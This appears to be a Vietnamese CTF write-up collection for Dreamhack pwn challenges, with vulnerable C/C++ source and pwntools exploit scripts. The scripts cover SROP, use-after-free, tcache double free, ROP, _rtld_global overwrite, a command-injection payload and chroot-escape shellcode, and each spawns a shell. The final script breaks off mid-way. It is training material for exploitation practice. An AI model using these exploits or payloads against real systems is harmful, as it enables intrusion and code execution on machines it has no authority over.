# SigReturn-Oriented Programming
![image](https://hackmd.io/_uploads/HyfOSwR2zg.png)
Ta có lỗi bof
`elf.bss()` lấy địa chỉ vùng .bss, là vùng nhớ có quyền ghi. Chúng ta dùng vùng này để lưu payload thứ hai và tạo fake stack.
Tuy nhiên, ta không biết trước địa chỉ buffer trên stack vì ASLR có thể làm địa chỉ stack thay đổi.
Vì binary được biên dịch với `-no-pie`, chúng ta có thể sử dụng địa chỉ cố định của vùng `.bss`.
Ý tưởng:
- Stage 1: Dùng SROP để gọi `read()`, ghi payload thứ hai vào `.bss`, đồng thời chuyển stack sang đó.
- Stage 2: Dùng SROP một lần nữa để gọi execve("/bin/sh", NULL, NULL). 
```python=
from pwn import *


elf = context.binary = ELF('./srop', checksec=False)

# p = process(elf.path)
p = remote("host3.dreamhack.games", 17325)
pop_rax = 0x00000000004004eb 
syscall = 0x00000000004004ec
bss = elf.bss() + 0x200   # stack giả


# Stage 1: read(0, bss, 0x400)
f1 = SigreturnFrame()
f1.rax = 0          # syscall read
f1.rdi = 0          # file descriptor 0 ( stdin)
f1.rsi = bss        # địa chỉ ghi dữ liệu 
f1.rdx = 0x400      # số byte đọc
f1.rsp = bss        # pivot stack
f1.rip = syscall
f1.eflags = 0x202

payload1 = (
    b'A' * 24
    + p64(pop_rax)
    + p64(15)
    + bytes(f1)
)
# sau khi thực thi xong chương trình sẽ return vào vùng dữ liệu mới trên stack
# Stage 2: execve("/bin/sh", 0, 0)
f2 = SigreturnFrame()
f2.rax = 59   # syscall execve
f2.rdi = bss + 16 + len(bytes(f2))    # con trỏ trỏ tới /bin/sh , 
# Payload 2 nằm bắt đầu tại bss. Nó gồm p64(pop_rax) (8 bytes) + p64(15) (8 bytes)
# + bytes(f2) (khung sigreturn) + chuỗi /bin/sh\x00. Vậy chuỗi /bin/sh
# sẽ nằm chính xác ở vị trí bss + 8 + 8 + chiều_dài_f2
f2.rsi = 0
f2.rdx = 0
f2.rsp = bss + 0x350
f2.rip = syscall
f2.eflags = 0x202

payload2 = (
    p64(pop_rax)
    + p64(15)
    + bytes(f2)
    + b'/bin/sh\x00'
)

p.send(payload1)
p.send(payload2)
p.interactive()

```
![image](https://hackmd.io/_uploads/rkDfduAhGl.png)
# pwn-library
```cpp=
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

struct bookstruct{
	char bookname[0x20];
	char* contents;
};

__uint32_t booksize;
struct bookstruct listbook[0x50];
struct bookstruct secretbook;

void booklist(){
	printf("1. theori theory\n");
	printf("2. dreamhack theory\n");
	printf("3. einstein theory\n");
}

int borrow_book(){
	if(booksize >= 0x50){
		printf("[*] book storage is full!\n");
		return 1;
	}
	__uint32_t select = 0;
	printf("[*] Welcome to borrow book menu!\n");
	booklist();
	printf("[+] what book do you want to borrow? : ");
	scanf("%u", &select);
	if(select == 1){
		strcpy(listbook[booksize].bookname, "theori theory");
		listbook[booksize].contents = (char *)malloc(0x100);
		memset(listbook[booksize].contents, 0x0, 0x100);
		strcpy(listbook[booksize].contents, "theori is theori!");
	} else if(select == 2){
		strcpy(listbook[booksize].bookname, "dreamhack theory");
		listbook[booksize].contents = (char *)malloc(0x200);
		memset(listbook[booksize].contents, 0x0, 0x200);
		strcpy(listbook[booksize].contents, "dreamhack is dreamhack!");
	} else if(select == 3){
		strcpy(listbook[booksize].bookname, "einstein theory");
		listbook[booksize].contents = (char *)malloc(0x300);
		memset(listbook[booksize].contents, 0x0, 0x300);
		strcpy(listbook[booksize].contents, "einstein is einstein!");

	} else{
		printf("[*] no book...\n");
		return 1;
	}
	printf("book create complete!\n");
	booksize++;
	return 0;
}

int read_book(){
	__uint32_t select = 0;
	printf("[*] Welcome to read book menu!\n");
	if(!booksize){
		printf("[*] no book here..\n");
		return 0;
	}
	for(__uint32_t i = 0; i<booksize; i++){
		printf("%u : %s\n", i, listbook[i].bookname);
	}
	printf("[+] what book do you want to read? : ");
	scanf("%u", &select);
	if(select > booksize-1){
		printf("[*] no more book!\n");
		return 1;
	}
	printf("[*] book contents below [*]\n");
	printf("%s\n\n", listbook[select].contents);
	return 0;
}

int return_book(){
	printf("[*] Welcome to return book menu!\n");
	if(!booksize){
		printf("[*] no book here..\n");
		return 1;
	}
	if(!strcmp(listbook[booksize-1].bookname, "-----returned-----")){
		printf("[*] you alreay returns last book!\n");
		return 1;
	}
	free(listbook[booksize-1].contents);
	memset(listbook[booksize-1].bookname, 0, 0x20);
	strcpy(listbook[booksize-1].bookname, "-----returned-----");
	printf("[*] lastest book returned!\n");
	return 0;
}

int steal_book(){
	FILE *fp = 0;
	__uint32_t filesize = 0;
	__uint32_t pages = 0;
	char buf[0x100] = {0, };
	printf("[*] Welcome to steal book menu!\n");
	printf("[!] caution. it is illegal!\n");
	printf("[+] whatever, where is the book? : ");
	scanf("%144s", buf);
	fp = fopen(buf, "r");
	if(!fp){
		printf("[*] we can not find a book...\n");
		return 1;
	} else {
		fseek(fp, 0, SEEK_END);
    	filesize = ftell(fp);
    	fseek(fp, 0, SEEK_SET);
		printf("[*] how many pages?(MAX 400) : ");
		scanf("%u", &pages);
		if(pages > 0x190){
			printf("[*] it is heavy!!\n");
			return 1;
		}
		if(filesize > pages){
			filesize = pages;
		}
		secretbook.contents = (char *)malloc(pages);
		memset(secretbook.contents, 0x0, pages);
		__uint32_t result = fread(secretbook.contents, 1, filesize, fp);

		if(result != filesize){
			printf("[*] result : %u\n", result);
			printf("[*] it is locked..\n");
			return 1;
		}
		
		memset(secretbook.bookname, 0, 0x20);
		strcpy(secretbook.bookname, "STOLEN BOOK");
		printf("\n[*] (Siren rangs) (Siren rangs)\n");
		printf("[*] Oops.. cops take your book..\n");
		fclose(fp);
		return 0;
	}

}


void menuprint(){
	printf("1. borrow book\n");
	printf("2. read book\n");
	printf("3. return book\n");
	printf("4. exit library\n");
}
void main(){
	__uint32_t select = 0;
	printf("\n[*] Welcome to library!\n");
	setvbuf(stdin, 0, 2, 0);
	setvbuf(stdout, 0, 2, 0);
	while(1){
		menuprint();
		printf("[+] Select menu : ");
		scanf("%u", &select);
		switch(select){
			case 1:
				borrow_book();
				break;
			case 2:
				read_book();
				break;
			case 3:
				return_book();
				break;
			case 4:
				printf("Good Bye!");
				exit(0);
				break;
			case 0x113:
				steal_book();
				break;
			default:
				printf("Wrong menu...\n");
				break;
		}
	}
}
```
![image](https://hackmd.io/_uploads/S1T3-jkpfl.png)
ta có lỗi uaf đây , khi không gán `*listbook[booksize-1].contents = 0`.
ta có 1 chức năng ẩn `stealbook` khi nhập `0x113`
![image](https://hackmd.io/_uploads/S1bWSRoypGx.png)
hàm này yêu cầu nhập đường dẫn file, hỏi số byte muốn đọc .
malloc với kích thước ta nhập và dùng fread đọc file đó vào con trỏ `secretbook.contents`.
vấn đề tiếp là hàm này không có phần in ra dữ liệu , chỉ có cách duy nhất là qua `read_book()`.
Lợi dụng lỗi uaf, ta sẽ chọn book 1
![image](https://hackmd.io/_uploads/Hym5ln1azx.png)
Nó malloc(0x100) , free nó đi , rồi gọi `steal_book`, malloc(256(0x100)) thì sẽ dùng lại cái chunk đã free , đọc file flag vào cái chunk này rồi dùng `Read_file`.
# uaf_overwrite
```cpp=
// Name: uaf_overwrite.c
// Compile: gcc -o uaf_overwrite uaf_overwrite.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

struct Human {
  char name[16];
  int weight;
  long age;
};

struct Robot {
  char name[16];
  int weight;
  void (*fptr)();
};

struct Human *human;
struct Robot *robot;
char *custom[10];
int c_idx;

void print_name() { printf("Name: %s\n", robot->name); }

void menu() {
  printf("1. Human\n");
  printf("2. Robot\n");
  printf("3. Custom\n");
  printf("> ");
}

void human_func() {
  int sel;
  human = (struct Human *)malloc(sizeof(struct Human));

  strcpy(human->name, "Human");
  printf("Human Weight: ");
  scanf("%d", &human->weight);

  printf("Human Age: ");
  scanf("%ld", &human->age);

  free(human);    // uaf
}

void robot_func() {
  int sel;
  robot = (struct Robot *)malloc(sizeof(struct Robot));

  strcpy(robot->name, "Robot");
  printf("Robot Weight: ");
  scanf("%d", &robot->weight);

  if (robot->fptr)
    robot->fptr();
  else
    robot->fptr = print_name;

  robot->fptr(robot);

  free(robot);
}

int custom_func() {
  unsigned int size;
  unsigned int idx;
  if (c_idx > 9) {
    printf("Custom FULL!!\n");
    return 0;
  }

  printf("Size: ");
  scanf("%d", &size);

  if (size >= 0x100) {
    custom[c_idx] = malloc(size);       // malloc tùy ý
    printf("Data: ");
    read(0, custom[c_idx], size - 1);

    printf("Data: %s\n", custom[c_idx]);

    printf("Free idx: ");
    scanf("%d", &idx);

    if (idx < 10 && custom[idx]) {
      free(custom[idx]);
      custom[idx] = NULL;
    }
  }

  c_idx++;
}

int main() {
  int idx;
  char *ptr;

  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);

  while (1) {
    menu();
    scanf("%d", &idx);
    switch (idx) {
      case 1:
        human_func();
        break;
      case 2:
        robot_func();
        break;
      case 3:
        custom_func();
        break;
    }
  }
}

```
![image](https://hackmd.io/_uploads/ByGOSnk6Mg.png)
Ta có struct Human và Robot tương đương nhau.
![image](https://hackmd.io/_uploads/BkU3S3kTGg.png)
Với hàm human ta thấy sau khi nhập thông tin , ta có lỗi uaf.
![image](https://hackmd.io/_uploads/SJIBLnJTMx.png)
Tiếp tục hàm robot,do cùng size, nó sẽ malloc lại struct human, sau khi nhập weight nó sẽ thực thi hàm `fptr()` mà do dùng lại chunk tù human , nó sẽ thực thi trường age trong human.
Bài này ta sẽ sử dụng one_gadget : 
![image](https://hackmd.io/_uploads/BkfUd3yaGx.png)
Để leak libc, ta sẽ dùng `unsortedbin` leak ở chức năng 3: 
![image](https://hackmd.io/_uploads/rJ_OO3y6fl.png)
Nó cho phép ta malloc tùy ý .
Ta sẽ lợi dụng này để leak như sau : 
```
custom(0x500, "A", -1)   # tạo A, không free
custom(0x500, "B", 0)    # tạo B rồi free A : guard chunk B
custom(0x500, "B", -1)      # cấp phát lại chunk A , nó sẽ trỏ tới fd
```
Tạo chunk `0`, tạo chunk 1 guard  rôì free chunk 0 để nó rơi vào unsorted-bin , rồi cấp phát chunk 2 chương trình sẽ sử dụng lại cái chunk này , ta cần ghi đè lại byte đầu 
![image](https://hackmd.io/_uploads/ByOcHAgTMx.png)
```python=
def human(weight, age):
    p.sendlineafter(">", "1")
    p.sendlineafter(": ", str(weight))
    p.sendlineafter(": ", str(age))

def robot(weight):
    p.sendlineafter(">", "2")
    p.sendlineafter(": ", str(weight))


def custom(size, data, idx):
    p.sendlineafter(">", "3")
    p.sendlineafter(": ", str(size))
    p.sendafter(": ", data)
    p.sendlineafter(": ", str(idx))


custom(0x500, "A", -1)   # tạo A, không free
custom(0x500, "A", 0)    # tạo B rồi free A : guard chunk B
custom(0x500, "C", -1)      # cấp phát lại chunk A , nó sẽ trỏ tới fd

lb = u64(p.recvline()[:-1].ljust(8, b"\x00")) - 0x3ebc42
og = lb + 0x10a41c

human("1", og)
robot("1")


print(hex(lb))


p.interactive()
```
# Tcache-dup
```cpp=
// gcc -o tcache_dup tcache_dup.c -no-pie
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

char *ptr[10];

void alarm_handler() {
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int create(int cnt) {
    int size;

    if (cnt > 10) {
        return -1;
    }
    printf("Size: ");
    scanf("%d", &size);

    ptr[cnt] = malloc(size);

    if (!ptr[cnt]) {
        return -1;
    }

    printf("Data: ");
    read(0, ptr[cnt], size);
}

int delete() {
    int idx;

    printf("idx: ");
    scanf("%d", &idx);

    if (idx > 10) {
        return -1;
    }

    free(ptr[idx]);
}

void get_shell() {
    system("/bin/sh");
}

int main() {
    int idx;
    int cnt = 0;

    initialize();

    while (1) {
        printf("1. Create\n");
        printf("2. Delete\n");
        printf("> ");
        scanf("%d", &idx);

        switch (idx) {
            case 1:
                create(cnt);
                cnt++;
                break;
            case 2:
                delete();
                break;
            default:
                break;
        }
    }

    return 0;
}

```
bài có hàm `get_shell` đây là mục tiêu của ta
![image](https://hackmd.io/_uploads/BkcdqCe6Gx.png)
![image](https://hackmd.io/_uploads/Hy0_cRlTze.png)
Ta có lỗi uaf ở đây , ở đây ta sẽ sủ dụng lỗi double free
trên libc-2.27 ta có thể free 2 lần mà không gặp lỗi như các libc khác.
```python=
got_free = 0x601018


create(80, b"A")
create(80, b"B")

sla(b"> ", b"2")          # free B
sla(b"idx: ", b"1")

sla(b"> ", b"2") 
sla(b"idx: ", b"0")

sla(b"> ", b"2")          # double free
sla(b"idx: ", b"0")       # bins: 0 ->0 ->1 ->null

sla(b"> ", b"1")          # 0 -> got
sla(b"Size: ", b"80")
sa(b"Data: ", p64(got_free))    

get_shell = 0x400ab0
sla(b"> ", b"1")           # lấy chunk 0 ra 
sla(b"Size: ", b"80")
sa(b"Data: ",  b"A" * 8)

sla(b"> ", b"1")          # lấy chunk got ra
sla(b"Size: ", b"80")
sa(b"Data: ",  p64(get_shell))


p.interactive()
```
# validator
![image](https://hackmd.io/_uploads/rkZndWMTMl.png)
![image](https://hackmd.io/_uploads/ryNhdZGazg.png)
Script:
```python=
pop_rdi = 0x4006f3
pop_rsi_r15 = 0x4006f1
pop_rdx = 0x40057b

read_plt = 0x400470
exit_got = 0x601028

# execve("/bin//sh", NULL, NULL)
shellcode = asm(shellcraft.sh())

# Bypass validator
payload = b"DREAMHACK!"
payload += b"A"

for i in range(11, 136):
    payload += bytes([136 - i])


# read(0, exit_got, len(shellcode))
payload += p64(pop_rdi)
payload += p64(0)

payload += p64(pop_rsi_r15)
payload += p64(exit_got)

payload += p64(pop_rdx)
payload += p64(len(shellcode))


payload += p64(read_plt) # thực thi read, lúc này đang trở stdin 

payload += p64(exit_got)  # đọc xong thì return lại => shellcode được thực thi 

p.send(payload)
p.send(shellcode)           

p.interactive()
```
# Return to Library
![image](https://hackmd.io/_uploads/HkKnI0B6fe.png)
```python=
sa(b"Buf: ", payload)
p.recvuntil(b"A" * 0x39)
canary = u64(b"\x00" +p.recv(7))
print(hex(canary))

system = exe.plt.system
binsh =  next(exe.search(b"/bin/sh\x00"))
ret =0x0000000000400596
pop_rdi = 0x0000000000400853
payload = flat(
    b"A" * 0x38,
    canary,
    0,
    ret,
    pop_rdi,
    binsh,
    system
               )

sa(b"Buf: ", payload)
p.interactive()
```
# Overwrite_rtld_global
![image](https://hackmd.io/_uploads/SyRfZ1LTGg.png)
Bài này ta không dùng được one_gadget.
Bình thường, khi chương trình kết thúc, `_dl_fini()` sẽ gọi
```cpp=
_dl_rtld_lock_recursive(&_rtld_global._dl_load_lock);
```
Trong đó:
- `_dl_rtld_lock_recursive: Function pointer` : chứa địa chỉ hàm khóa.
- `_dl_load_lock`: Cấu trúc khóa được truyền vào làm đối số.

Nếu ta có thể thay đổi 
```cpp=
_dl_rtld_lock_recursive → system
_dl_load_lock           → "/bin/sh\x00"
```
thì có thể lấy được shell
```python=
p.recvuntil(b"stdout: ")
leak = int(p.recvline(), 16)
print(hex(leak))

libc_base = leak - 0x3ec760
ld_base = libc_base + 0x3f1000
rtld_global = ld_base + ld.symbols['_rtld_global']

dl_rtld_lock_recursive = rtld_global + 0xf00
dl_load_lock = rtld_global + 0x908

system = libc_base + libc.symbols['system']


sla(b"> ", b"1")
sla(b"addr: ",str(dl_rtld_lock_recursive).encode() )
sla(b"data: ", str(system).encode() )

sla(b"> ", b"1")
sla(b"addr: ",str(dl_load_lock).encode() )
sla(b"data: ", str(b"/bin/sh\x00").encode() )

sla(b"> ", b"2")
p.interactive()

```
# Tcache Poisoning
![image](https://hackmd.io/_uploads/S1nnDEIpzg.png)
Ta thấy có lỗi uaf ở `2. Free`.
sử dụng one_gadget , cần leak địa chỉ, ta dùng got 
```python=
def create(size, data):
    p.sendlineafter(b'4. Edit\n', b'1')
    sla(b"Size: ", str(size).encode())
    p.sendafter(b"Content: ", data)

stdout = exe.symbols['stdout']

create(17, b'A' * 16)

slna(b'4. Edit\n', 2)             # free lần 1
slna(b'4. Edit\n', 4)              # chọn edit
sa(b"Edit chunk: ", b'A' * 16)     # clear key
slna(b'4. Edit\n', 2)             # free lần 2 , tạo double free
slna(b'4. Edit\n', 4)
sa(b"Edit chunk: ", p64(stdout) + p64(0))    # A-> stdout


create(1, b'')  # lấy chunk A
create(1, b'')  # chunk chứa got stdout


slna(b"4. Edit\n", 3)   # print

p.recvuntil(b"Content: ")
leak = p.recvuntil(b"1. Allocate\n", drop=True)
stdout_addr = u64(leak[:8].ljust(8, b"\x00"))
log.success(f"stdout leak: {hex(stdout_addr)}")

libc = stdout_addr - 0x3ec760
one_gadget = libc + 0x4f432
__free_hook  = libc +  0x3ed8e8


create(50, b'A' * 16)
slna(b'4. Edit\n', 2)             # free lần 1
slna(b'4. Edit\n', 4)             # edit
sa(b"Edit chunk: ", b'B' * 16)     # clear key
slna(b'4. Edit\n', 2)             # free lần 2
slna(b'4. Edit\n', 4)             # edit
sa(b"Edit chunk: ", p64(__free_hook) + p64(0))

create(50, b"CCCC")
create(50, p64(one_gadget))
slna(b'4. Edit\n', 2)        # free
slna(b'4. Edit\n', 2)        # free => gây lỗi double free


p.interactive()
```
# cmd_center
![image](https://hackmd.io/_uploads/HJYIT6qaMe.png)
Do `ipconfig` là biến nằm trên stack nên có thể ghi đè bằng lỗi bof,
Payload : `payload = b"A" * 32 + b"ifconfig" + b";/bin/sh\x00"`
Thực thi `system(ifconfig;/bin/sh\x00)`, dấu `;` là thực thi tuần tự nên nó sẽ vừa in địa chỉ ip vừa có shell.
# send_sig
![image](https://hackmd.io/_uploads/HyJXaKo6Gl.png)
![image](https://hackmd.io/_uploads/rJz7atspMe.png)
Không có gadget rdi => srop
```python=

pop_rax = 0x4010ae
syscall = 0x4010b0
binsh = 0x402000

frame =  SigreturnFrame()

frame.rax = 59
frame.rdi = binsh
frame.rsi = 0
frame.rdx =0 
frame.rip = syscall

payload = b"A" * 0x10
payload += p64(pop_rax)
payload += p64(15)
payload += p64(syscall)
payload += bytes(frame)
p.sendafter(b"Signal:", payload)

p.interactive()

```
# cube
![image](https://hackmd.io/_uploads/ryyhi3nTzg.png)
Bài cho ta nhập shellcode, tối đa 80 bytes.
![image](https://hackmd.io/_uploads/H1lGni32pMe.png)
Hàm thực thi `chroot("/home/cube/cube_box");` để thay đổi thư mục gốc hiện tại của tiến trình thành `/home/cube/cube_box`.
Tác dụng của lệnh này là cô lập tiến trình ở cấp độ hệ thống file. Tiến trình sẽ không thể truy cập trực tiếp các tệp tin và thư mục nằm ở thư mục cha của đường dẫn này.
- System call `chroot(const char *path)` (viết tắt của "change root") được thiết kế để thay đổi thư mục gốc (root directory - /) của tiến trình hiện tại và tất cả các tiến trình con của nó.
- Khi bạn gọi `chroot("/home/cube/cube_box")`, thư mục `/home/cube/cube_box` trở thành gốc `/` mới.
- Bất kỳ nỗ lực nào truy cập file thông qua đường dẫn tuyệt đối (ví dụ: `/etc/passwd`) sẽ bị hệ điều hành dịch thành `/home/cube/cube_box/etc/passwd`.
- Tiến trình không thể truy cập các thư mục nằm ngoài nhánh cây thư mục mới này.

Hướng khai thác: System call `chroot` chỉ thay đổi thư mục gốc (/), nhưng KHÔNG thay đổi thư mục làm việc hiện tại (Current Working Directory - cwd)..Kernel Linux không ngăn cản process mang quyền `root` gọi `chroot` thêm lần nữa.
Ta có trạng thái:
```cmd=
Root directory: /home/cube/cube_box
Current directory: /home/cube
```
hàm `sandbox()` chỉ gọi `chroot("/home/cube/cube_box");` mà quên không gọi lệnh `chdir()` để di chuyển thư mục làm việc hiện tại (Current Working Directory - CWD) vào trong lồng (jail).
Vì CWD không thay đổi và vẫn nằm lơ lửng bên ngoài thư mục gốc mới, tiến trình không thực sự bị giam.
![image](https://hackmd.io/_uploads/B1Li06haze.png)
Đầu tiên ta gọi `chdir("..")` 8 lần , nó tương đương `cd ../../../../../../../../` : thoát khỏi thư mục hiện tại và chạm đến thư mục `root` của hệ điều hành.
Khi gọi `chdir("..")`, hệ điều hành sẽ dịch chuyển cwd lên một cấp.
Vì tiến trình đang đứng ngoài Sandbox (hoặc ở ranh giới), việc gọi .. sẽ không bị chặn bởi cơ chế giới hạn gốc của Sandbox. Nó sẽ di chuyển ngược lên cây thư mục thực sự của hệ thống (ví dụ: từ `/home/cube/cube_box` lùi về `/home/cube`, rồi lùi về `/home`, và cuối cùng lùi về /).
Đến bước này, tiến trình đã đứng ở gốc hệ thống thật, nhưng về mặt logic, cấu trúc chroot cũ vẫn tồn tại (nếu dùng đường dẫn tuyệt đối, nó vẫn trỏ vào lồng).
![image](https://hackmd.io/_uploads/Sy7RyRh6Me.png)
- Gọi chroot(".") (thiết lập gốc mới tại chính thư mục hiện tại).
- Do thư mục hiện tại (.) lúc này đang là gốc thực sự của hệ điều hành
- `chroot(".")` sẽ thay thế Sandbox cũ bằng một Sandbox mới bao trùm toàn bộ hệ thống file gốc.

Do bị giới hạn 80 bytes nên không thể gọi 8 lần như trên được, cần dùng vòng lặp
```python=
sc = asm(r'''
    push 0x2e2e             # dấu ..
    mov rdi, rsp

    push 8
    pop r12

    xor eax, eax

loop_up:
    mov al, 80
    syscall
    dec r12d
    jnz loop_up

    push 0x2e
    mov rdi, rsp
    mov al, 161
    syscall

    xor eax, eax
    push rax

    movabs rbx, 0x68732f2f6e69622f
    push rbx
    mov rdi, rsp

    push rax
    push rdi
    mov rsi, rsp

    xor edx, edx

    push 59
    pop rax
    syscall
''', arch='amd64')
print("Shellcode length:", len(sc))
print("Shellcode hex:", sc.hex())
sla(b"Give me shellcode: ", sc)
```
# mining game
Source:
```cpp=
// g++ -o main main.cpp

#include <iostream>
#include <vector>
#include <string>
#include <random>
#include <chrono>
#include <thread>
#include <csignal>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <unistd.h>

#define CMD_MINING                  1
#define CMD_SHOW_MINERAL_BOOK       2
#define CMD_EDIT_MINERAL_BOOK       3
#define CMD_EXIT                    4

#define MAX_DESCRIPTION_SIZE 0x10

typedef void (*DESC_FUNC)(void);

/* Initialization */

void get_shell()
{
    system("/bin/sh");
}

void alarm_handler(int trash)
{
    std::cout << "TIME OUT" << std::endl;
    exit(-1);
}

void __attribute__((constructor)) initialize(void)
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(60);
}

/* Print functions */

void print_banner()
{
    std::cout << "I love minerals!" << std::endl;
}

void print_menu()
{
    std::cout << std::endl << "[Menu]" << std::endl;
    std::cout << "1. Mining" << std::endl;
    std::cout << "2. Show mineral book" << std::endl;
    std::cout << "3. Edit mineral book" << std::endl;
    std::cout << "4. Exit program" << std::endl;
}

void print_scandium_description()
{
    std::cout << "Name        : Scandium" << std::endl;
    std::cout << "Symbol      : Sc" << std::endl;
    std::cout << "Description : A silvery-white metallic d-block element" << std::endl;
}

void print_yttrium_description()
{
    std::cout << "Name        : Yttrium" << std::endl;
    std::cout << "Symbol      : Y" << std::endl;
    std::cout << "Description : A silvery-metallic transition metal chemically similar to the lanthanides" << std::endl;
}

void print_lanthanum_description()
{
    std::cout << "Name        : Lanthanum" << std::endl;
    std::cout << "Symbol      : La" << std::endl;
    std::cout << "Description : A soft, ductile, silvery-white metal that tarnishes slowly when exposed to air" << std::endl;
}

void print_cerium_description()
{
    std::cout << "Name        : Cerium" << std::endl;
    std::cout << "Symbol      : Ce" << std::endl;
    std::cout << "Description : A soft, ductile, and silvery-white metal that tarnishes when exposed to air" << std::endl;
}

void print_praseodymium_description()
{
    std::cout << "Name        : Praseodymium" << std::endl;
    std::cout << "Symbol      : Pr" << std::endl;
    std::cout << "Description : A soft, silvery, malleable and ductile metal, valued for its magnetic, electrical, chemical, and optical properties" << std::endl;
}

std::vector<DESC_FUNC> rare_earth_description_funcs = {
    print_scandium_description,
    print_yttrium_description,
    print_lanthanum_description,
    print_cerium_description,
    print_praseodymium_description
};

/* Utils */

int get_int(const char* prompt = ">> ")
{
    std::cout << prompt;

    int x;
    std::cin >> x;
    return x;
}

std::string get_string(const char* prompt = ">> ")
{
    std::cout << prompt;

    std::string x;
    std::cin >> x;
    return x;
}

int get_rand_int(int start, int end)
{
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<int> dis(start, end);

    return dis(gen);
}

/* Classes */

class Mineral 
{
public:
    virtual void print_description() const = 0;
};

class UndiscoveredMineral : public Mineral
{
public:
    UndiscoveredMineral(std::string description_)
    {
        strncpy(description, description_.c_str(), MAX_DESCRIPTION_SIZE);
    }

    void print_description() const override 
    {
        std::cout << "Name        : Unknown" << std::endl;
        std::cout << "Symbol      : Un" << std::endl;
        std::cout << "Description : " << description << std::endl;
    }

    char description[MAX_DESCRIPTION_SIZE];
};

class RareEarth : public Mineral
{
public:
    RareEarth(DESC_FUNC description_)
    : description(description_)
    {

    }

    void print_description() const override 
    {
        if ( description )
            description();
    }

    DESC_FUNC description;   
};

/* Action functions */

std::vector<Mineral *> minerals;

void mining()
{
    std::cout << "[+] Mining..." << std::endl;
    std::this_thread::sleep_for(std::chrono::milliseconds(get_rand_int(100, 1000)));

    if ( get_rand_int(1, 100) <= 50 )
    {
        std::cout << "[+] Congratulations! you found an *undiscovered* mineral!" << std::endl;
        
        std::string description = get_string("Please enter mineral's description : ");
        minerals.push_back(new UndiscoveredMineral(description));
    }

    else if ( get_rand_int(1, 100) <= 5 )
    {
        std::cout << "[+] You found a rare-earth element!" << std::endl;
        
        DESC_FUNC description = rare_earth_description_funcs[get_rand_int(0, rare_earth_description_funcs.size() - 1)];
        minerals.push_back(new RareEarth(description));
        minerals.back()->print_description();
    }

    else {
        std::cout << "[!] Found nothing" << std::endl;
    }
        
    return;
}

void edit_mineral_book()
{
    int index = get_int("[?] Index : ");

    if ( index < 0 || index >= minerals.size() )
    {
        std::cout << "[!] Invalid index" << std::endl;
        return;
    }

    std::string description = get_string("Please enter mineral's description : ");
    strncpy(
        static_cast<UndiscoveredMineral*>(minerals[index])->description,
        description.c_str(),
        MAX_DESCRIPTION_SIZE
    );
}

void show_mineral_book()
{
    for ( int index = 0; index < minerals.size(); index++ )
    {
        std::cout << "--------------------" << std::endl;
        std::cout << "Index       : " << index << std::endl;
        minerals[index]->print_description();
    }

    std::cout << std::endl;
}

/* Main function */

int main(){
    print_banner();

    while(1){
        print_menu();

        int selector = get_int();

        switch (selector){
            case CMD_MINING:
                mining();
                break;

            case CMD_SHOW_MINERAL_BOOK:
                show_mineral_book();
                break;

            case CMD_EDIT_MINERAL_BOOK:
                edit_mineral_book();
                break;

            case CMD_EXIT:
                return 0;

            default:
                std::cout << "[!] You select wrong number!" << std::endl;
                break;
        }
    }
    return 0;    
}
```
Ta có 2 class quan trọng:
```cpp=
class UndiscoveredMineral : public Mineral
{
public:
    char description[0x10];
};
```
và
```cpp=
class RareEarth : public Mineral
{
public:
    DESC_FUNC description;
};
```
Cả hai đều kế thừa từ `Mineral`, là class có virtual function:
```cpp=
class Mineral
{
public:
    virtual void print_description() const = 0;
};
```
Bài cho ta đào khoáng sản
Loại 1: UndiscoveredMineral : Đây là khoáng sản chưa xác định, được nhập mô tả cho nó.
```cmd=
[+] Congratulations! you found an *undiscovered* mineral!
Please enter mineral's description : AAAAA
```

Loại 2:RareEarth : Đây là khoáng sản đất hiếm., có sẵn thông tin
```cmd=
[+] You found a rare-earth element!
Name        : Scandium
Symbol      : Sc
Description : A silvery-white metallic d-block element
```




Chương trình có 1 base class và 2 derived class. Base class Mineral có hàm ảo virtual void `print_description()` const = 0;
Trên binary x86-64 với GCC, mỗi `object` sẽ có một con trỏ `vptr` ở đầu, dùng để truy cập `virtual table`.
![image](https://hackmd.io/_uploads/ByZF7810Ge.png)
ta sẽ khai thác ở điểm này.
Ta sẽ nhìn lại hàm edit:
```cpp=
void edit_mineral_book()
{
    int index = get_int("[?] Index : ");

    if ( index < 0 || index >= minerals.size() )
        return;

    std::string description = get_string(
        "Please enter mineral's description : "
    );

    strncpy(
        static_cast<UndiscoveredMineral*>(minerals[index])->description,
        description.c_str(),
        0x10
    );
}
```
Bài có lỗ hổng type confusion 
Ta có dòng `static_cast<UndiscoveredMineral*>(minerals[index])`
`minerals` là một vector chứa `Mineral*`, gồm cả `UndiscoveredMineral` và `RareEarth`.

Nhưng chương trình không kiểm tra `object` thực tế thuộc `class` nào, mà luôn coi nó là `UndiscoveredMineral`.

Khi chọn index của một `RareEarth`, chương trình sẽ ghi dữ liệu người dùng vào `offset +0x08`, tức là đè lên:
`DESC_FUNC description;`.
Tiếp tục xem hàm
```cpp=
void RareEarth::print_description() const
{
    if (description)
        description();
}
```
Nó gọi trực tiếp địa chỉ đang lưu trong `description`.
Ta sẽ thay đổi thành `get_shell()`
```python=

#!/usr/bin/env python3
from pwn import *

context.binary = exe = ELF('./main', checksec=False)
context.log_level = 'info'

GET_SHELL = 0x402576

def start():
    if args.REMOTE:
        return remote('host3.dreamhack.games', 13514)
    return process(exe.path)

p = start()

index = 0
rare_index = None

p.recvuntil(b'>> ')

# Stage 1: Tim RareEarth
while rare_index is None:
    p.sendline(b'1')

    # Co hai kha nang:
    # 1. Can nhap description cho UndiscoveredMineral
    # 2. Tro ve menu (RareEarth hoac Found nothing)
    output = p.recvuntil([
        b"Please enter mineral's description : ",
        b">> "
    ])

    if b"Please enter mineral's description : " in output:
        p.sendline(b'A')
        index += 1
        p.recvuntil(b'>> ')

    elif b"You found a rare-earth element!" in output:
        rare_index = index
        index += 1
        log.success(f"Found RareEarth at index {rare_index}")

    else:
